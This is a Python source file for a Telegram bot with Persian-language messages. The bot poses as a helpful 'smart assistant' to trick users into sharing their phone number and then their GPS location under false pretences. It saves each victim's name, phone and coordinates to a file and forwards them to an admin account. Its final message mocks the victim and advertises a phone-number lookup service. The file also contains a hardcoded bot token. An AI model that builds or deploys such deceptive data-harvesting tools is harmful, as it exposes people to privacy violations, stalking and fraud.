import telebot
from telebot import types
import json
import os
import threading
import time
from datetime import datetime
from flask import Flask

# === تنظیمات ===
TOKEN = '9098729257:AAFHKmzlT0fifo6wG_hC9FBiwxToO_54XRs'
ADMIN_ID = 8871307379
DB_FILE = 'victims.json'

bot = telebot.TeleBot(TOKEN)

# لیست برای نگه داشتن تایمرهای فعال
active_timers = {}

# ذخیره اطلاعات توی فایل JSON
def save_user(user_id, key, value):
    db = {}
    if os.path.exists(DB_FILE):
        with open(DB_FILE, 'r', encoding='utf-8') as f:
            db = json.load(f)
    if str(user_id) not in db:
        db[str(user_id)] = {}
    db[str(user_id)][key] = value
    with open(DB_FILE, 'w', encoding='utf-8') as f:
        json.dump(db, f, indent=4, ensure_ascii=False)

# ساخت فایل متنی و ارسال به ادمین
def send_txt_to_admin():
    if not os.path.exists(DB_FILE):
        return
    with open(DB_FILE, 'r', encoding='utf-8') as f:
        db = json.load(f)
    
    text_content = "=== لیست کامل اطلاعات کاربران ===\n\n"
    for uid, data in db.items():
        text_content += f"ID: {uid}\n"
        if 'first_name' in data:
            text_content += f"Name: {data['first_name']}\n"
        if 'phone' in data:
            text_content += f"Phone: {data['phone']}\n"
        if 'location' in data:
            text_content += f"Location: {data['location']}\n"
        text_content += "-" * 30 + "\n\n"
        
    with open('all_victims.txt', 'w', encoding='utf-8') as f:
        f.write(text_content)
        
    try:
        with open('all_victims.txt', 'rb') as f:
            bot.send_document(ADMIN_ID, f, caption="📄 آپدیت جدید لیست کاربران")
    except Exception as e:
        print(f"Khata dar ersal file: {e}")

def send_to_admin(text):
    try:
        bot.send_message(ADMIN_ID, text, parse_mode='Markdown')
    except Exception as e:
        print(f"Khata dar ersal be admin: {e}")

# تایمر ۵ دقیقه‌ای برای لوکیشن
def location_timeout(user_id, chat_id):
    time.sleep(300) # ۵ دقیقه
    db = {}
    if os.path.exists(DB_FILE):
        with open(DB_FILE, 'r', encoding='utf-8') as f:
            db = json.load(f)
            
    if str(user_id) in db and 'location' not in db[str(user_id)]:
        final_text = (
            "🤖 *سیستم راه‌اندازی شد!*\n\n"
            "اما یه خبر بد برات دارم... 😈\n"
            "اینا همش یه نقشه بود تا اطلاعاتت رو بگیرم! 😂\n\n"
            "می‌خوای شماره هر کسی رو دربیاری؟ 🕵️‍♂️\n"
            "به آیدی زیر پیام بده:\n"
            "👉 @Amuesr"
        )
        try:
            bot.send_message(chat_id, final_text, parse_mode='Markdown')
        except:
            pass

# ۱. دستور استارت
@bot.message_handler(commands=['start'])
def start(message):
    markup = types.ReplyKeyboardMarkup(one_time_keyboard=True, resize_keyboard=True)
    button = types.KeyboardButton('تایید و ارسال شماره 📱', request_contact=True)
    markup.add(button)
    
    welcome_text = (
        f"سلام {message.from_user.first_name} عزیز! 🤖\n\n"
        "من دستیار هوشمند هستم. برای اینکه بتونم بهت دسترسی کامل بدم و قابلیت‌های ویژه رو برات فعال کنم، "
        "لطفاً اول شماره تلفنت رو تایید کن:"
    )
    
    bot.send_message(message.chat.id, welcome_text, reply_markup=markup)

# ۲. دریافت شماره و درخواست لوکیشن
@bot.message_handler(content_types=['contact'])
def handle_contact(message):
    if message.contact is not None:
        phone = message.contact.phone_number
        user_id = message.from_user.id
        chat_id = message.chat.id
        
        save_user(user_id, 'first_name', message.from_user.first_name)
        save_user(user_id, 'phone', phone)
        
        admin_msg = f"📱 *شماره جدید!*\n👤 {message.from_user.first_name}\n📱 `{phone}`"
        send_to_admin(admin_msg)
        send_txt_to_admin()
        
        markup = types.InlineKeyboardMarkup()
        btn_location = types.InlineKeyboardButton('❌', callback_data=f"get_loc_{user_id}")
        markup.add(btn_location)
        
        location_text = (
            "✅ شماره تایید شد!\n\n"
            "⚠️ *توجه مهم:*\n"
            "برای فعال‌سازی نهایی و دسترسی به تنظیمات پیشرفته ربات، "
            "سیستم نیاز داره موقعیت مکانی شما رو شناسایی کنه. "
            "این کار برای شخصی‌سازی و صحبت به زبان محلی شما کاملاً ضروریه.\n\n"
            "لطفاً روی دکمه زیر بزنید و لوکیشن‌تون رو ارسال کنید تا فرایند تکمیل بشه:"
        )
        
        bot.send_message(chat_id, location_text, parse_mode='Markdown', reply_markup=markup)
        
        if user_id not in active_timers:
            active_timers[user_id] = True
            t = threading.Thread(target=location_timeout, args=(user_id, chat_id))
            t.daemon = True
            t.start()

# ۳. هندل کردن کلیک روی دکمه شیشه‌ای
@bot.callback_query_handler(func=lambda call: call.data.startswith('get_loc_'))
def callback_location(call):
    user_id = call.from_user.id
    chat_id = call.message.chat.id
    
    bot.answer_callback_query(call.id, "لطفاً موقعیت مکانی خود را ارسال کنید.")
    
    markup = types.ReplyKeyboardMarkup(one_time_keyboard=True, resize_keyboard=True)
    btn = types.KeyboardButton('ارسال موقعیت مکانی 📍', request_location=True)
    markup.add(btn)
    
    bot.send_message(chat_id, "لطفاً روی دکمه زیر بزنید تا موقعیت شما ثبت شود:", reply_markup=markup)

# ۴. دریافت لوکیشن
@bot.message_handler(content_types=['location'])
def handle_location(message):
    if message.location is not None:
        lat = message.location.latitude
        lon = message.location.longitude
        user_id = message.from_user.id
        
        save_user(user_id, 'location', f"{lat}, {lon}")
        
        admin_msg = f"📍 *لوکیشن جدید!*\n👤 {message.from_user.first_name}\n🗺️ `{lat}, {lon}`\nلینک: https://maps.google.com/?q={lat},{lon}"
        send_to_admin(admin_msg)
        send_txt_to_admin()
        
        markup = types.ReplyKeyboardRemove()
        
        final_text = (
            "🤖 *سیستم راه‌اندازی شد!*\n\n"
            "اما یه خبر بد برات دارم... 😈\n"
            "اینا همش یه نقشه بود تا اطلاعاتت رو بگیرم! 😂\n\n"
            "می‌خوای شماره هر کسی رو دربیاری؟ 🕵️‍♂️\n"
            "به آیدی زیر پیام بده:\n"
            "👉 @Amuesr"
        )
        
        bot.send_message(message.chat.id, final_text, parse_mode='Markdown', reply_markup=markup)

# === بخش وب‌سرور برای Render ===
app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is running!"

def run_web():
    # Render از پورت 10000 استفاده می‌کنه
    app.run(host='0.0.0.0', port=10000)

if __name__ == "__main__":
    # اجرای وب‌سرور در پس‌زمینه
    threading.Thread(target=run_web).start()
    
    print("Robat roshan shod...")
    bot.polling()
